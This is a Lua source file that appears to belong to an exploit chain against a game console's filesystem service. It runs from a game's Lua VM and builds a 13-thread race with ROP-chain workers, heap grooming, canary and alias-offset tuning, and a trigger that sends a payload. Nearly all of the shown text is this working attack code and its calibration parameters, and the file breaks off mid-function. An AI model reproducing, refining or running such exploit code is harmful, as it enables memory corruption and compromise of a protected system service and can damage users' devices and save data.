-- s2_race.lua — Attempt setup, config, and 13-worker frame construction
-- Target: Switch 2 (Ounce) — Seedsow Lullaby (Artemis Lua 5.1 VM)

local P  = require("s2_prim")
local FS = require("s2_fs")
local WAVE = require("s2_wavecore")

-- Phase-1 safety layer (entry gate, exact accounting, commit touch). Optional so
-- an older save without s2_guard.lua still runs the pre-calibration behaviour.
local GUARD = nil
pcall(function() GUARD = require("s2_guard") end)
local AUTO = nil
pcall(function() AUTO = require("s2_auto") end)
local REGIME = nil
pcall(function() REGIME = require("s2_regime") end)

-- Regime gate state across attempts in this process: the boot gate runs once
-- (first attempt); the retry drain runs once before a retry whose alias
-- readback did not confirm.
local REGIME_STATE = { gate_done = false, played = false, retry_done = false }

local M = {}

local math_floor = math.floor
local str_sub    = string.sub
local str_format = string.format
local tbl_concat = table.concat

-- ---------------------------------------------------------------------------
-- 1. Configuration (Hybrid CivSwitchFS + Seedsow Hardware-Proven Parameters)
-- ---------------------------------------------------------------------------
function M.create_config(attempt_idx)
    local base_buckets = {0x14A0000, 0x13B0000, 0x1450000, 0x1400000, 0x1360000}
    local start_idx = ((attempt_idx or 1) - 1) % #base_buckets + 1
    local alias_offset = base_buckets[start_idx]
    local buckets = {alias_offset}
    for i = 1, #base_buckets do
        if base_buckets[i] ~= alias_offset then
            buckets[#buckets + 1] = base_buckets[i]
        end
    end
    local prefix_bytes = P.str_to_bytes(P.u64s(alias_offset) .. "AAAAAAAA\1\0")
    return {
        SLOT_SIZE                  = 0x800,
        attemptIndex               = attempt_idx or 1,
        WAVE_READ_SIZE             = 0x180000,
        DIRTY_FILE_SIZE            = 0x700000,  -- 7 MiB dirty write (1 MiB under the BC save cap)
        MAX_CONTROL_WAVES          = 13,
        MAX_COPY_ATTEMPTS          = 10,
        COPY_BATCHES               = 1,
        -- Time budgets so a retry storm aborts cleanly instead of looking
        -- frozen (the screen is frozen for the whole /eval).
        HEADER_INSTALL_BUDGET_MS   = 45000,
        PROMOTION_BUDGET_MS        = 90000,
        MAX_ADDRESS_CANDIDATES     = 5,
        MAX_POOL_REFINEMENT_READS  = 16,
        MAX_POOL_ANCHOR_CANDIDATES = 4,
        MAX_METADATA_ANCHOR_CHECKS = 48,
        MAX_METADATA_PAGE_PROBES   = 16,
        MAX_ROOT_LAYOUT_SCANS      = 4,
        CANARY_LENGTH              = 0x5A0,
        EXTENT_SIZE                = 0x2440,
        POSITIVE_FILL_SEGMENT      = 200,
        PINNING_ALLOCATION_BYTES   = nil,       -- Dynamically measured on Wave 1 (7440 Demo / 8224 Retail)
        HEAP_JITTER_BYTES          = 192,
        -- Phase 2: qualification requires the allocator to settle back to the
        -- pre-wave baseline exactly, instead of tolerating 192 bytes of drift.
        -- A false negative only costs an extra wave (the wave simply is not
        -- qualified), so this is safe to leave on.
        EXACT_ACCOUNTING           = true,
        ENTRY_FREE_STATES          = nil,
        ENTRY_POLL_LIMIT           = 40,
        ENTRY_POLL_DELAY_MS        = 20,
        WAVE_SETTLE_POLLS          = 12,
        -- Commit-mutex strategy: one byte per 16 KiB block instead of a contiguous
        -- multi-MiB File.Write. Off until measured on hardware.
        USE_COMMIT_TOUCH           = false,
        COMMIT_TOUCH_BLOCKS        = 64,
        COMMIT_TOUCH_STRIDE        = 0x4000,
        -- Phase 1: native accounting checks in the trigger worker's ROP chain.
        -- The trigger verifies the pin/clear/pre replies and the pin handle
        -- before sending the payload, and blanks the payload if any check fails.
        -- NATIVE_ACCOUNTING_PROBE additionally sends a cmd-1009 from the trigger
        -- worker (adds one FS request in the window; off until measured).
        -- NATIVE_ACCOUNTING_EXACT additionally compares the pre reply's
        -- free-byte word against the value learned from a qualified wave.
        NATIVE_ACCOUNTING          = true,
        NATIVE_ACCOUNTING_PROBE    = false,
        NATIVE_ACCOUNTING_EXACT    = false,
        -- Phase 1: pin all 13 workers to one available core with distinct
        -- priorities (commit highest, trigger lowest) so dispatch order is
        -- deterministic. Off by default: the roleDelays were tuned for the
        -- unpinned scheduler and need re-calibration before pinning is enabled.
        PIN_WORKERS                = false,
        ALIAS_OFFSET               = alias_offset,
        ALIAS_BUCKETS              = buckets,
        -- CivSwitchFS readback slots: slot 0 = alias offset, slot 1 = alias
        -- offset + CONTROL_SIZE (primed before the copy so a copy that landed
        -- one descriptor off shows a moved baseline).
        ALIAS_READBACK_SLOTS       = 2,
        MARKER_OFFSET              = 0x2340,    -- Dynamically scanned for "canary" in initial read
        -- Positive-wave aim ladder, ascending. The canary flip needs the
        -- trigger's copy buffer exactly MARKER bytes below the canary path
        -- buffer: 0x2340 for a three-page free run (4 guard chunks = 0xCC0
        -- carved). A marker below the true distance stops inside the free run
        -- (harmless miss); the campaign advances only after such a qualified
        -- miss, so it never jumps past the run. 0x1340 (two-page run) is not
        -- listed: the free run below the canary path buffer is at least the
        -- three-page reservation span, and a marker below the real distance
        -- only spends a wave.
        POSITIVE_MARKERS           = {0x2340},
        -- CivSwitchFS "Ultima Fury" anchor group: open a 59-object class-13
        -- reservation group (the anchor) before the wave's group and close it
        -- right after the wave's group opens. The anchor consumes the small
        -- free span the wave's group would otherwise carve (leaving a 1-page
        -- remainder that turns the run below the canary path buffer into 4
        -- pages), so the wave's group's slab comes from a larger free block
        -- and the canary path buffer's span lands right above it: the run
        -- below the canary path buffer is the 3-page wave group slab.
        ANCHOR_GROUP               = true,
        -- The alias install's anchor (opened before the init group, held
        -- through the copy waves and closed after the bucket loop) is
        -- separate: it consumes the small free block the campaign anchor
        -- leaves behind so the init group's slab comes from a larger block
        -- and the candidate's array lands directly above it.
        ANCHOR_GROUP_ALIAS         = true,
        -- Command-400 objects held for the whole attempt (0x20 bytes each,
        -- 128 per page). 512 = four pages of class-2 spans, which drains the
        -- small free spans before the campaign. Off: with the burst the
        -- campaign still failed once in four runs (the 4-page run persisted),
        -- the leak found 0 in two of four, and the burst's domain session adds
        -- a wrapper to the capture window (ROOT: wrappers=40). Not a reliable
        -- improvement; the deterministic placement is the real fix.
        CLASS2_BURST_OBJECTS       = 0,
        WINDOW_MINIMUM_CACHE_HELD  = 0x2600,
        FIELD_MINIMUM_CACHE_HELD   = 0x2600,    -- Issue #3 fix for Seedsow Demo & Retail
        MONITORING_ROUNDS          = 4,
        -- CivSwitchFS "Ultima Fury" heap warm-up: before the first attempt's
        -- baseline, open WARMUP_NEIGHBORS content storages, read
        -- WARMUP_PRIME_BLOCKS blocks of CONTROL_SIZE each, close them (no
        -- writes, no handles kept). Lands the buffer manager in the state
        -- every sweep attempt leaves behind.
        WARMUP_NEIGHBORS           = 6,
        WARMUP_PRIME_BLOCKS        = 16,
        -- CivSwitchFS "Ultima Fury" regime gate: counter 3 (buffer-manager
        -- level) target and the two drain passes (cache mount 1 MiB files,
        -- save write-park 7 MiB files). The target is Civ VII-calibrated;
        -- Seedsow's fresh counter 3 is logged by the gate before any drain.
        -- Off on Seedsow: the fresh counter 3 is 0x4000 (in band), but the
        -- level GROWS with the dirty writes across runs (0x4000 -> 0x4a0000
        -- after ~10 runs) and the save write-park battery increases it instead
        -- of draining it (0x498000 -> 0x49c000). At >= 0x480000 the leak finds
        -- 0 candidates, so the gate is disabled until a Seedsow drain exists.
        REGIME_GATE                = false,
        REGIME_TARGET_C3           = 0x40000,
        REGIME_DRAIN_MAX_CYCLES    = 8,
        REGIME_DRAIN_FILE_BYTES    = 0x700000,
        REGIME_DRAIN_SAVE_GUARD_BYTES = 0x1000000,
        REGIME_CACHE_FILE_BYTES    = 0x100000,
        REGIME_CACHE_MAX_CYCLES    = 8,
        REGIME_CACHE_FREE_GUARD_BYTES = 0x800000,
        -- CivSwitchFS "Ultima Fury" game-thread freeze: pause the game's
        -- nn::os threads (svcSetThreadActivity) while the waves run so the
        -- game's own FS traffic cannot move the page heap. Off by default:
        -- needs a console test (a paused thread holding an FS lock could
        -- block the wave's requests).
        FREEZE_GAME_THREADS        = false,
        CACHE_READ_SIZE            = 0x200000,  -- 2 MiB widened read
        CONTROL_SIZE               = 0x4000,    -- 16 KiB cache block
        ROOT_CAPTURE_SIZE          = 0x4D8000,
        ROOT_CAPTURE_BACK          = 0x500000,
        ROOT_CAPTURE_GAP           = 0x28000,
        ROOT_CAPTURE_CHUNK         = 0x28000,
        ROOT_CAPTURE_CHUNKS        = 31,
        CACHE_ALIAS_PREFIX         = prefix_bytes,
        triggerInitialDelayNs      = 2400000,
        roleDelays  = {0, 300000, 350000, 450000, 550000, 650000, 1700000, 2000000, 2150000, 2800000},
        guardDelays = {0, 150000},
        roleLabels  = {"commit", "bottleneck", "frag0", "frag1", "frag2", "frag3",
                       "canary", "filler0", "filler1", "release", "guard0", "guard1", "trigger"},
        -- CivSwitchFS dose accounting: the guards that must be in flight at the
        -- trigger's start (each holds two class-42 chunks of the copy slab).
        GUARD_ROLES = {"guard0", "guard1"},
        throughRoles = {"commit", "frag0", "frag1", "frag2", "frag3"},
        heldRoles    = {"canary", "filler0", "filler1", "guard0", "guard1"},
        overlapRoles = {"commit", "frag0", "frag1", "frag2", "frag3",
                        "canary", "filler0", "filler1", "guard0", "guard1"},
    }
end

function M.set_alias_offset(config, new_offset)
    config.ALIAS_OFFSET = new_offset
    config.CACHE_ALIAS_PREFIX = P.str_to_bytes(P.u64s(new_offset) .. "AAAAAAAA\1\0")
end

function M.log_attempt_summary(config, hit, elapsed_ms, log_fn)
    if not log_fn then return end
    log_fn(str_format("RACE[#%d]: profile=0x%x alias=0x%x %s (%dms)",
        config.attemptIndex or 1,
        config.WAVE_READ_SIZE or 0x10000,
        config.ALIAS_OFFSET or 0,
        hit and "HIT" or "MISS",
        math_floor((elapsed_ms or 0) + 0.5)))
end

-- ---------------------------------------------------------------------------
-- 2. Setup Steps (S1–S10): Sessions, Leftover Cleanup, Scratch Tree & Frames
-- ---------------------------------------------------------------------------
function M.cleanup_leftover_scratch(fs, saved_handle, log_fn, scan_ns2_gap)
    local removed = {}
    -- 0. Remove any s2_run.log from save:/ so root directory layout matches reference
    local log_entry = fs.ipc_get_entry_type(saved_handle, "/s2_run.log")
    if log_entry.transport == 0 and log_entry.result == 0 then
        fs.ipc_delete_file(saved_handle, "/s2_run.log")
        removed[#removed + 1] = "/s2_run.log"
    end
    -- 1. Check /hole (single GetEntryType, zero directory allocation when absent)
    local hole_entry = fs.ipc_get_entry_type(saved_handle, "/hole")
    if hole_entry.transport == 0 and hole_entry.result == 0 then
        fs.ipc_file_invalidate(saved_handle, "/hole/commit_data", 0x800000)
        fs.ipc_file_invalidate(saved_handle, "/hole/big8", 0x800000)
        fs.remove_scratch_tree(saved_handle, "/hole")
        removed[#removed + 1] = "/hole"
    end
    -- 2. Only list "/" for leftover /NS2_GAP_* when save space is low (commit 0b188bd:
    -- opening IDirectory before the wave perturbs the fsp-srv heap)
    if scan_ns2_gap then
        local root_list = fs.ipc_list_directory(saved_handle, "/", 3)
        for _, entry in ipairs(root_list.entries or {}) do
            if entry.type == 0 and str_sub(entry.name, 1, 8) == "NS2_GAP_" then
                local dir_path = "/" .. entry.name
                fs.ipc_file_invalidate(saved_handle, dir_path .. "/commit_data", 0x1000000)
                fs.remove_scratch_tree(saved_handle, dir_path)
                removed[#removed + 1] = dir_path
            end
        end
    end
    if #removed > 0 then
        fs.ipc_commit(saved_handle)
        if log_fn then
            log_fn("SETUP: cleaned leftover scratch: " .. tbl_concat(removed, ", "))
        end
    end
    return removed
end

function M.setup_attempt(rt, fs, config, log_fn)
    local function log(msg) if log_fn then log_fn(msg) end end

    local root_session = fs.open_fsp_session()
    if root_session == 0 then
        return {ok = false, failureReason = "fsp-session-open-failed"}
    end
    if AUTO then AUTO.reset() end

    -- CivSwitchFS "Ultima Fury" regime gate: read counter 3 (buffer-manager
    -- level) before the attempts; drain it into the shot band when it sits
    -- above REGIME_TARGET_C3. The boot gate runs once per process; a retry
    -- whose alias readback did not confirm replays the drain once.
    if REGIME and config.REGIME_GATE then
        if not REGIME_STATE.gate_done then
            REGIME_STATE.gate_done = true
            local ok_g, gate_res = pcall(REGIME.run, rt, fs, config, log, {retry = false})
            if ok_g and gate_res and gate_res.ok then
                REGIME_STATE.played = gate_res.played == true
            else
                log("REGIME GATE: failed (" ..
                    tostring(ok_g and gate_res and gate_res.error or gate_res) .. ")")
            end
        elseif not REGIME_STATE.played and not REGIME_STATE.retry_done and
               _G.S2_ALIAS_CONFIRMED == false then
            REGIME_STATE.retry_done = true
            REGIME_STATE.played = true
            local ok_r, retry_res = pcall(REGIME.run, rt, fs, config, log,
                {retry = true, fileBase = "p1-drain"})
            if not ok_r or not retry_res or not retry_res.ok then
                log("REGIME RETRY: drain failed (" ..
                    tostring(ok_r and retry_res and retry_res.error or retry_res) .. ")")
            end
        end
    end

    -- CivSwitchFS "Ultima Fury" heap warm-up: open WARMUP_NEIGHBORS content
    -- storages, read WARMUP_PRIME_BLOCKS blocks of CONTROL_SIZE each, close
    -- them. No writes, no handles kept; lands the buffer manager in the state
    -- every sweep attempt leaves behind so the first campaign wave sees the
    -- same heap the later attempts do.
    if (config.WARMUP_NEIGHBORS or 0) > 0 then
        local warm_buf = rt.alloc_page(0x1000)
        local primed = 0
        for _ = 1, config.WARMUP_NEIGHBORS do
            local wh = fs.open_content_storage(root_session)
            if wh == 0 then break end
            local ok_p = true
            for bi = 0, (config.WARMUP_PRIME_BLOCKS or 16) - 1 do
                local wr = fs.ipc_storage_read(wh, bi * config.CONTROL_SIZE, 16, warm_buf)
                if wr.error ~= 0 then ok_p = false break end
            end
            rt.close_handle(wh)
            if not ok_p then break end
            primed = primed + 1
        end
        log(str_format("HEAP WARMUP: primed=%d/%d blocks=%d",
            primed, config.WARMUP_NEIGHBORS, config.WARMUP_PRIME_BLOCKS or 16))
    end

    -- Entry-state gate (see s2_guard.open_meas): abort before creating anything if
    -- the settled allocator state is not one of the accepted values.
    local guard, gate_error = nil, nil
    if GUARD then
        guard, gate_error = GUARD.open_meas(rt, fs, config, root_session, log)
        if gate_error then
            rt.close_handle(root_session)
            gate_error.ok = false
            return gate_error
        end
    end
    local meas = guard
    local settle = guard and guard.settle or nil

    local pkt_buf = rt.alloc_page(0x2000)
    local save_mount = rt.get_mount_handle("save")
    if not save_mount then
        if guard then guard.release() end
        rt.close_handle(root_session)
        return {ok = false, failureReason = "save-mount-unavailable"}
    end

    local saved_handle     = fs.clone_object(save_mount.handle, save_mount.objId)
    local temporary_handle = fs.clone_object(save_mount.handle, save_mount.objId)
    if saved_handle == 0 or temporary_handle == 0 then
        if saved_handle ~= 0 then rt.close_handle(saved_handle) end
        if temporary_handle ~= 0 then rt.close_handle(temporary_handle) end
        if guard then guard.release() end
        rt.close_handle(root_session)
        return {ok = false, failureReason = "save-filesystem-clone-failed"}
    end

    -- Clean any leftover /hole or /NS2_GAP_* from an interrupted prior run
    local removed_scratch = M.cleanup_leftover_scratch(fs, saved_handle, log_fn)
    if removed_scratch and #removed_scratch > 0 then
        rt.wait_ms(300)
    end

    local SCRATCH_DIR     = "/hole"
    local dirty_file_path = SCRATCH_DIR .. "/commit_data"
    local canary_path     = FS.normalized_path(SCRATCH_DIR .. "/canary", config.CANARY_LENGTH)
    local selected_dir    = SCRATCH_DIR .. "/selected"
    local salt            = tostring(math_floor(rt.get_tick() % 1000000000))
    local segments        = {"S0_" .. salt, "S1_" .. salt, "S2_" .. salt}
    local marker_path     = SCRATCH_DIR .. "/" .. segments[1] .. "/" .. segments[2] .. "/" .. segments[3] .. "/SPAN_MARKER"

    local storage_handle, trigger_handle, extent_trigger_handle, aux_storage_handle = 0, 0, 0, 0
    local save_clones, root_clones = {}, {}
    local function fail_setup(reason, has_scratch)
        if has_scratch then
            fs.ipc_file_invalidate(saved_handle, dirty_file_path, config.DIRTY_FILE_SIZE)
            fs.remove_scratch_tree(saved_handle, SCRATCH_DIR)
        end
        if guard then guard.release() end
        for _, h in ipairs(save_clones) do rt.close_handle(h) end
        for _, h in ipairs(root_clones) do rt.close_handle(h) end
        rt.close_handle(trigger_handle)
        rt.close_handle(extent_trigger_handle)
        rt.close_handle(aux_storage_handle)
        rt.close_handle(storage_handle)
        rt.close_handle(saved_handle)
        rt.close_handle(temporary_handle)
        rt.close_handle(root_session)
        return {ok = false, failureReason = reason}
    end

    local space_before = fs.ipc_free_space(saved_handle, "/")
    if space_before.error ~= 0 or space_before.bytes <= (config.DIRTY_FILE_SIZE + 0x410000) then
        M.cleanup_leftover_scratch(fs, saved_handle, log_fn, true)
        space_before = fs.ipc_free_space(saved_handle, "/")
        if space_before.error ~= 0 or space_before.bytes <= (config.DIRTY_FILE_SIZE + 0x410000) then
            return fail_setup("insufficient-save-free-space", false)
        end
    end

    if fs.ipc_create_directory(saved_handle, SCRATCH_DIR) ~= 0 or fs.ipc_commit(saved_handle) ~= 0 then
        return fail_setup("scratch-root-create-failed", true)
    end

    if fs.ipc_create_file(saved_handle, dirty_file_path, config.DIRTY_FILE_SIZE) ~= 0 then
        return fail_setup("dirty-file-create-failed", true)
    end

    -- Create nested canary parent directories + 1-byte canary file
    local parts = {}
    for seg in canary_path:sub(2):gmatch("[^/]+") do
        parts[#parts + 1] = seg
    end
    for i = 2, #parts - 1 do
        local sub_dir = "/" .. tbl_concat(parts, "/", 1, i)
        local rc = fs.ipc_create_directory(saved_handle, sub_dir)
        if rc ~= 0 and (rc % 0x400000) ~= 0x402 then
            return fail_setup("canary-mkdir-failed", true)
        end
    end
    if fs.ipc_create_file(saved_handle, canary_path, 1) ~= 0 then
        return fail_setup("canary-file-create-failed", true)
    end

    -- Measure empty-path abort control result
    local abort_ctrl = fs.ipc_get_entry_type(saved_handle, "", 1)
    local abort_control_canonical = (abort_ctrl.result or 0x202) % 0x400000

    if fs.ipc_create_directory(saved_handle, selected_dir) ~= 0 then
        return fail_setup("selected-dir-create-failed", true)
    end

    local running = SCRATCH_DIR
    for i = 1, #segments do
        running = running .. "/" .. segments[i]
        if fs.ipc_create_directory(temporary_handle, running) ~= 0 then
            return fail_setup("span-dir-create-failed", true)
        end
    end
    if fs.ipc_create_file(temporary_handle, marker_path, 1) ~= 0 then
        return fail_setup("span-marker-create-failed", true)
    end

    -- Commit the scratch tree before any wave: its metadata must not still be dirty when a
    -- wave writes DIRTY_FILE_SIZE bytes, or both together can pass the ~8 MiB save cap.
    local tree_commit, tree_tx = fs.ipc_commit(saved_handle)
    if tree_commit ~= 0 or tree_tx ~= 0 then
        return fail_setup("scratch-tree-commit-failed", true)
    end

    -- Open primary IStorage + clones
    local storage_before = fs.read_free_counters(root_session, pkt_buf)
    storage_handle = fs.open_content_storage(root_session)
    local storage_after  = fs.read_free_counters(root_session, pkt_buf)
    if storage_handle == 0 then
        return fail_setup("primary-storage-open-failed", true)
    end
    local storage_open_cost = (storage_before and storage_after) and (storage_before[6] - storage_after[6]) or nil
    if storage_open_cost and storage_open_cost >= 0x400 and storage_open_cost <= 0x40000 then
        config.MEASURED_STORAGE_COST = storage_open_cost
        if AUTO then AUTO.record("cmd200", storage_open_cost, log) end
    end

    local sz_info = fs.ipc_storage_get_size(storage_handle)
    config.STORAGE_SIZE = sz_info.size
    -- Do NOT read from storage_handle before Wave 1 (commit 0b188bd &CivSwitchFS setup.mjs):
    -- pre-wave storage reads warm the cache block and perturb the fsp-srv heap, stopping the canary flip.
    if _G.S2_MARKER_OFFSET then
        config.MARKER_OFFSET = _G.S2_MARKER_OFFSET
    end

    for i = 1, 6 do
        local h = fs.clone_fs_session(saved_handle)
        if h == 0 then return fail_setup("save-clone-failed-" .. i, true) end
        save_clones[i] = h
    end
    for i = 1, 4 do
        local h = fs.clone_fs_session(root_session)
        if h == 0 then return fail_setup("root-clone-failed-" .. i, true) end
        root_clones[i] = h
    end
    trigger_handle        = fs.clone_fs_session(saved_handle)
    extent_trigger_handle = fs.clone_fs_session(temporary_handle)
    aux_storage_handle    = fs.open_content_storage(root_session)
    if trigger_handle == 0 or extent_trigger_handle == 0 or aux_storage_handle == 0 then
        return fail_setup("trigger-or-aux-open-failed", true)
    end

    -- Allocate packet & path buffers
    local extent_total  = config.EXTENT_SIZE + 1
    local trigger_buf   = rt.alloc_page(0x2000)
    local fragment_bufs = {}
    for i = 1, 4 do fragment_bufs[i] = rt.alloc_page(0x2000) end

    local canary_buf_mem = rt.alloc_page(0x1000)
    rt.wr_str(canary_buf_mem, canary_path)

    local guard_path   = FS.normalized_path(SCRATCH_DIR .. "/absent", 0x300)
    local guard_path_c = str_sub(guard_path, 1, #guard_path - 1) .. "C"
    local guard_buf0   = rt.alloc_page(0x1000)
    local guard_buf1   = rt.alloc_page(0x1000)
    rt.wr_str(guard_buf0, guard_path)
    rt.wr_str(guard_buf1, guard_path_c)

    local filler_src  = "/NS2_SRC00000000"
    local filler_dst  = FS.normalized_path(SCRATCH_DIR .. "/page_absent", 0x7EF)
    local filler_buf0 = rt.alloc_page(0x1000)
    local filler_buf1 = rt.alloc_page(0x1000)
    rt.wr_str(filler_buf0, filler_src)
    rt.wr_str(filler_buf1, filler_dst)

    -- Path-pair control check (RenameFile cmd 5 must return 0x202)
    local fc_rc, fc_tx = fs.ipc_rename_file(saved_handle, filler_src, filler_dst, 16, 0x7F0)
    local gc_rc, gc_tx = fs.ipc_rename_file(saved_handle, guard_path, guard_path_c, 0x301, 0x301)
    if fc_tx ~= 0 or (fc_rc % 0x400000) ~= 0x202 or gc_tx ~= 0 or (gc_rc % 0x400000) ~= 0x202 then
        return fail_setup("path-pair-control-failed", true)
    end

    -- Build 13 request packet pages (REQ[1..13] for roles 0..12)
    local REQ = {}
    for i = 1, 13 do REQ[i] = rt.alloc_page(0x2000) end
    local bottleneck_recv = rt.alloc_page(config.WAVE_READ_SIZE + 0x2000)

    local req_strs = {}
    -- Role 0 (REQ[1]): Commit (cmd 10, ctx 3)
    req_strs[1] = P.apply_context(P.packet(10, ""), 3)
    -- Role 1 (REQ[2]): IStorage::Read (cmd 0, B descriptor, ctx 9)
    req_strs[2] = P.apply_context(P.packet(0, P.u64s(0) .. P.u64s(config.WAVE_READ_SIZE), {
        b = {{addr = bottleneck_recv, size = config.WAVE_READ_SIZE, mode = 1}}
    }), 9)
    -- Roles 2..5 (REQ[3..6]): fragment cmd 1002, ctx 3
    for i = 1, 4 do
        req_strs[2 + i] = P.apply_context(P.packet(1002, "", {
            x = {{addr = fragment_bufs[i], size = config.SLOT_SIZE}}
        }), 3)
    end
    -- Role 6 (REQ[7]): canary GetEntryType (cmd 7, ctx 9)
    req_strs[7] = P.apply_context(P.packet(7, "", {
        x = {{addr = canary_buf_mem, size = #canary_path + 1}}
    }), 9)
    -- Roles 7..8 (REQ[8..9]): filler RenameFile (cmd 5, ctx 9)
    for idx = 8, 9 do
        req_strs[idx] = P.apply_context(P.packet(5, "", {
            x = {
                {addr = filler_buf0, size = 16, index = 0},
                {addr = filler_buf1, size = 0x7F0, index = 1}
            }
        }), 9)
    end
    -- Role 9 (REQ[10]): CloseObject (domain close)
    req_strs[10] = P.domain_close_object(1)
    -- Roles 10..11 (REQ[11..12]): guard RenameFile (cmd 5, ctx 9)
    for idx = 11, 12 do
        req_strs[idx] = P.apply_context(P.packet(5, "", {
            x = {
                {addr = guard_buf0, size = 0x301, index = 0},
                {addr = guard_buf1, size = 0x301, index = 1}
            }
        }), 9)
    end
    -- Role 12 (REQ[13]): trigger GetEntryType (cmd 7, ctx 9)
    req_strs[13] = P.apply_context(P.packet(7, "", {
        x = {{addr = trigger_buf, size = config.SLOT_SIZE}}
    }), 9)

    for i = 1, 13 do rt.wr(REQ[i], req_strs[i]) end

    local pin_pkt   = rt.alloc_page(0x2000)
    local clear_pkt = rt.alloc_page(0x2000)
    local pre_pkt   = rt.alloc_page(0x2000)
    local native_acct_pkt = rt.alloc_page(0x2000)
    local pin_str_200  = P.apply_context(P.packet(200, ""), 9)
    local pin_str_1009 = P.apply_context(P.packet(1009, ""), 9)
    local native_acct_str = P.apply_context(P.packet(1009, ""), 9)
    rt.wr(pin_pkt, pin_str_200)
    rt.wr(clear_pkt, pin_str_1009)
    rt.wr(pre_pkt, pin_str_1009)
    rt.wr(native_acct_pkt, native_acct_str)

    -- Gate & synchronization block
    local gate_block = rt.alloc_page(0x4000)
    local gates = {
        block              = gate_block,
        masterGate         = gate_block + 0x000,
        bottleneckDoneGate = gate_block + 0x100,
        groupReleasedGate  = gate_block + 0x200,
        guardLaunchedGate  = gate_block + 0x300,
        bottleneckFinished = gate_block + 0x400,
        completedFlag      = gate_block + 0x500,
        earlyHole          = gate_block + 0x600,
        sampledCompleted   = gate_block + 0x700,
        sampledEarlyHole   = gate_block + 0x800,
        zeroByte           = gate_block + 0x900,
        spacingDecision    = gate_block + 0xA00,
        roleDoneFlags      = gate_block + 0xB00,
        groupSessionSlot   = gate_block + 0xC00,
        triggerHandleSlot  = gate_block + 0xC08,
        createPinFlag      = gate_block + 0xA08,
        expectedPreFree    = gate_block + 0xA10,
        checkPreFreeFlag   = gate_block + 0xA18,
        pthreadSlots       = gate_block + 0x1000, -- 13 * 16 bytes
    }

    -- Build 13 worker plans & frames
    local wave_data = M.build_wave_infrastructure(rt, config, REQ, pin_pkt, clear_pkt, pre_pkt,
        save_clones, root_clones, storage_handle, root_session, trigger_buf, gates,
        native_acct_pkt, native_acct_str)

    -- Hold the class-2 burst for the whole attempt: the small free spans of
    -- the page heap are consumed before the campaign, so the reservation span
    -- and the copy buffer's class-42 slab come from a large free span and the
    -- canary path buffer lands right above the reservation span.
    local class2_burst = nil
    if (config.CLASS2_BURST_OBJECTS or 0) > 0 then
        class2_burst = fs.open_class2_burst(config.CLASS2_BURST_OBJECTS, pkt_buf)
        if class2_burst and class2_burst.ok then
            log(str_format("SETUP: class-2 burst held=%d", class2_burst.opened))
        else
            log("SETUP: class-2 burst failed (" .. tostring(class2_burst and class2_burst.error) .. ")")
            if class2_burst then fs.close_class2_burst(class2_burst) end
            class2_burst = nil
        end
    end

    log("SETUP: scratch tree & 13 pthread workers ready")
    if AUTO then log(AUTO.summary()) end
    return {
        ok                    = true,
        pktBuf                = pkt_buf,
        meas                  = meas,
        settle                = settle,
        release_meas          = function()
            if guard then guard.release() end
        end,
        ENTRY_FREE            = config.ENTRY_FREE,
        SCRATCH_DIR           = SCRATCH_DIR,
        dirtyFilePath         = dirty_file_path,
        canaryPath            = canary_path,
        selectedDir           = selected_dir,
        segments              = segments,
        abortControlCanonical = abort_control_canonical,
        extentTotal           = extent_total,
        triggerBuf            = trigger_buf,
        fragmentBufs          = fragment_bufs,
        REQ                   = REQ,
        reqStrs               = req_strs,
        pinPkt                = pin_pkt,
        clearPkt              = clear_pkt,
        prePkt                = pre_pkt,
        nativeAcctPkt         = native_acct_pkt,
        nativeAcctStr         = native_acct_str,
        pinStr200             = pin_str_200,
        pinStr1009            = pin_str_1009,
        config                = config,
        log_fn                = log_fn,
        gates                 = gates,
        waveData              = wave_data,
        handles = {
            rootSession            = root_session,
            savedHandle            = saved_handle,
            temporaryHandle        = temporary_handle,
            storageHandle          = storage_handle,
            auxiliaryStorageHandle = aux_storage_handle,
            saveClones             = save_clones,
            rootClones             = root_clones,
            triggerHandle          = trigger_handle,
            extentTriggerHandle    = extent_trigger_handle,
            pinHandle              = 0,
            candidateHandle        = 0,
            extraStorages          = {},
            class2Burst            = class2_burst,
        }
    }
end

-- ---------------------------------------------------------------------------
-- 3. 13-Worker Pthread + `longjmp` ROP Wave Infrastructure
-- ---------------------------------------------------------------------------
function M.build_wave_infrastructure(rt, config, REQ, pin_pkt, clear_pkt, pre_pkt,
    save_clones, root_clones, storage_handle, root_session, trigger_buf, gates,
    native_acct_pkt, native_acct_str)

    local SDK = rt.SDK
    local O   = P.OFFSETS.SDK
    local EVENT_WAIT   = SDK + O.EVENT_WAIT
    local EVENT_SIGNAL = SDK + O.EVENT_SIGNAL
    local SLEEP_SVC    = SDK + O.SVC_SLEEP_THREAD
    local TICK         = SDK + O.OS_TICK
    local SEND_USER    = SDK + O.SVC_SEND_SYNC_USER
    local MEMCPY       = SDK + O.MEMCPY
    local MEMSET       = SDK + O.MEMSET

    local function WAIT(g)     return {fn = EVENT_WAIT,   args = {g, 0, 0, 0}} end
    local function SIGNAL(g)   return {fn = EVENT_SIGNAL, args = {g, 0, 0, 0}} end
    local function SLEEP(ns)
        local scaled = math_floor((ns or 0) * rt.sleep_scale + 0.5)
        return {fn = SLEEP_SVC, args = {scaled, 0, 0, 0}}
    end
    local function TICK_CALL() return {fn = TICK,         args = {0, 0, 0, 0}} end
    local function SEND(pkt, h)
        return {fn = SEND_USER, args = {pkt, 0x1000, h, 0}, is_send = true, pkt = pkt}
    end
    local function SETB(dst, v) return {fn = MEMSET,      args = {dst, v, 1, 0}} end
    local function MCPY(dst, src, len) return {fn = MEMCPY, args = {dst, src, len, 0}} end

    local role_handles = {
        save_clones[1],                -- 0: commit
        storage_handle,                -- 1: bottleneck
        root_clones[1],                -- 2: frag0
        root_clones[2],                -- 3: frag1
        root_clones[3],                -- 4: frag2
        root_clones[4],                -- 5: frag3
        save_clones[2],                -- 6: canary
        save_clones[3],                -- 7: filler0
        save_clones[4],                -- 8: filler1
        {u32 = gates.groupSessionSlot},-- 9: release (dynamic u32 from groupSessionSlot)
        save_clones[5],                -- 10: guard0
        save_clones[6],                -- 11: guard1
        {u32 = gates.triggerHandleSlot}-- 12: trigger (dynamic u32 from triggerHandleSlot)
    }

    local plans = {}
    local send_logical_idx = {}
    local pin_logical_idx, clear_logical_idx, pre_logical_idx = -1, -1, -1
    local native_check = nil

    for i = 0, 12 do
        local steps = {WAIT(gates.masterGate)}
        if i < 10 then
            steps[#steps + 1] = SLEEP(config.roleDelays[i + 1])
        elseif i < 12 then
            steps[#steps + 1] = WAIT(gates.groupReleasedGate)
            steps[#steps + 1] = SLEEP(config.guardDelays[i - 9])
        else
